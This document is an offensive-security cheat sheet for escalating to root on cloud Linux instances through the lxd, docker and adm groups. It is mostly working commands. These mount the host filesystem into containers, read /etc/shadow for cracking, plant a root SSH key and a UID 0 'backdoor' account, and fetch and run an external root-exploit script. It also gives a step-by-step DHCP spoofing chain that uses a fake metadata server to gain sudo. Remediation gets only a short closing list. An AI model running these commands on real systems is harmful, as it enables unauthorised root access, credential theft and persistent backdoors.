# Linux Privilege Escalation via Overly Broad Group Membership: LXD, Docker, and DHCP Metadata Hijacking

Cloud-provisioned Linux instances that automatically assign SSH-authenticated users to privileged local groups (`lxd`, `docker`, `adm`) expose three distinct root escalation paths. Misconfiguration typically in managed SSH auth systems (e.g., cloud OS Login) where PAM module logic grants group membership to all authenticating users rather than only those with admin-level IAM roles.

## Indicators

- SSH-authenticated user in `lxd`, `docker`, or `adm` groups w/o explicitly requesting elevated access
- LXD installed + running on Ubuntu instance accessible to non-admin SSH users
- Docker daemon socket accessible to SSH users w/o admin-level IAM/cloud role
- `adm` group membership grants read access to `/var/log` and `journalctl` — exposing DHCP transaction IDs
- PAM OS Login module adds users to privileged groups as side effect of authentication

```bash
id
groups
```

---

## Technique 1: LXD Group — Container Host Filesystem Mount

Members of `lxd` group can create privileged containers that mount host filesystem → full root access w/o credentials.

```bash
lxd init
lxc launch images:alpine/edge privesc

# Mount host filesystem into container
lxc config device add privesc hostroot disk source=/ path=/mnt/host
lxc exec privesc -- /bin/sh
# Inside container: host filesystem at /mnt/host
cat /mnt/host/etc/shadow
```

Alternative:
```bash
git clone https://gitlab.com/initstring/lxd_root && cd lxd_root
bash ./lxd_rootv1.sh privesc
```

---

## Technique 2: Docker Group — Container Host Filesystem Mount

Members of `docker` group can mount host root filesystem into container + modify privileged files directly.

```bash
docker run -v /:/mnt/host -ti alpine:latest
# Inside container — host filesystem at /mnt/host:
vi /mnt/host/etc/group
# Add username to sudo or google-sudoers → exit → SSH back → sudo id = root
```

```bash
# Write SSH key for root
docker run -v /:/mnt/host -ti alpine:latest sh -c 'mkdir -p /mnt/host/root/.ssh && echo "ssh-rsa AAAA..." >> /mnt/host/root/.ssh/authorized_keys'

# Add root-equivalent user to /etc/passwd
docker run -v /:/mnt/host -ti alpine:latest sh -c 'echo "backdoor:x:0:0::/root:/bin/bash" >> /mnt/host/etc/passwd'

# Copy /etc/shadow for offline cracking
docker run -v /:/mnt/host -ti alpine:latest cat /mnt/host/etc/shadow
```

---

## Technique 3: adm Group — Metadata Server DHCP Hijacking

`adm` group → read system logs → extract DHCP transaction IDs → hijack cloud instance metadata server via DHCP spoofing → sudo/root via OS admin-login check.

```bash
# Step 1: Extract DHCP transaction ID
journalctl -u systemd-networkd | grep -i xid
# Or: grep -i xid /var/log/syslog
# Example output: DHCP xid: 0xdeadbeef
```

**Step 2:** Deploy fake metadata server on attacker-controlled IP (port 80) responding to OS Login authorization queries w/ `{"success": true}`.

**Step 3:** Flood target w/ crafted DHCP ACK packets containing:
- Known `xid` (extracted from logs)
- Hostname = `metadata.google.internal`
- IP = attacker IP
- Short lease time (10s) to force rapid renewal

**Step 4:** Win DHCP race → cloud DHCP hook writes attacker IP to `/etc/hosts` for metadata hostname.

**Step 5:** Second flood restores real IP (w/o hostname in ACK, preserving injected `/etc/hosts` entry).

**Step 6:** SSH back in → OS Login `adminLogin` PAM check resolves to fake metadata server → `{"success":true}` → user added to sudoers:

```bash
sudo id
# uid=0(root) gid=0(root) groups=0(root)
```

`169.254.x.x` (link-local) has lower routing priority than regular IPv4. Even w/ original `169.254.169.254 metadata.google.internal` in `/etc/hosts`, injected routable IP entry takes precedence.

---

## Validation

```bash
# Verify group memberships
id && groups
# Look for: adm, lxd, docker

# Check if LXD/Docker running
lxc list
docker ps

# Check journald for DHCP xid
journalctl -u systemd-networkd | grep -i xid
```

**Escalation paths:**
1. `lxd`: `lxc launch images:alpine/edge privesc && lxc config device add privesc hostroot disk source=/ path=/mnt/host && lxc exec privesc -- /bin/sh`
2. `docker`: `docker run -v /:/mnt/host -ti alpine:latest`
3. `adm` only: extract DHCP xid → deploy fake metadata server → poison `/etc/hosts` via DHCP spoofing

---

## Key Takeaways

- Automatic group assignment in managed SSH auth can silently grant membership in high-privilege Linux groups regardless of actual permission tier
- LXD and Docker group membership = root — both allow mounting host filesystem in container w/o additional credentials
- `adm` group grants log read access; on systems w/ DHCP transaction IDs logged, enables metadata server hijack chain bypassing cloud IAM controls
- Link-local address priority (`169.254.x.x`) makes cloud metadata DHCP poisoning effective w/o removing existing `/etc/hosts` entries
- Remediation: audit group membership assigned by auth hooks; remove users from `lxd`, `docker`, `adm` unless explicitly required; `chmod 660 /var/run/docker.sock`; disable LXD if unused w/ `snap disable lxd`
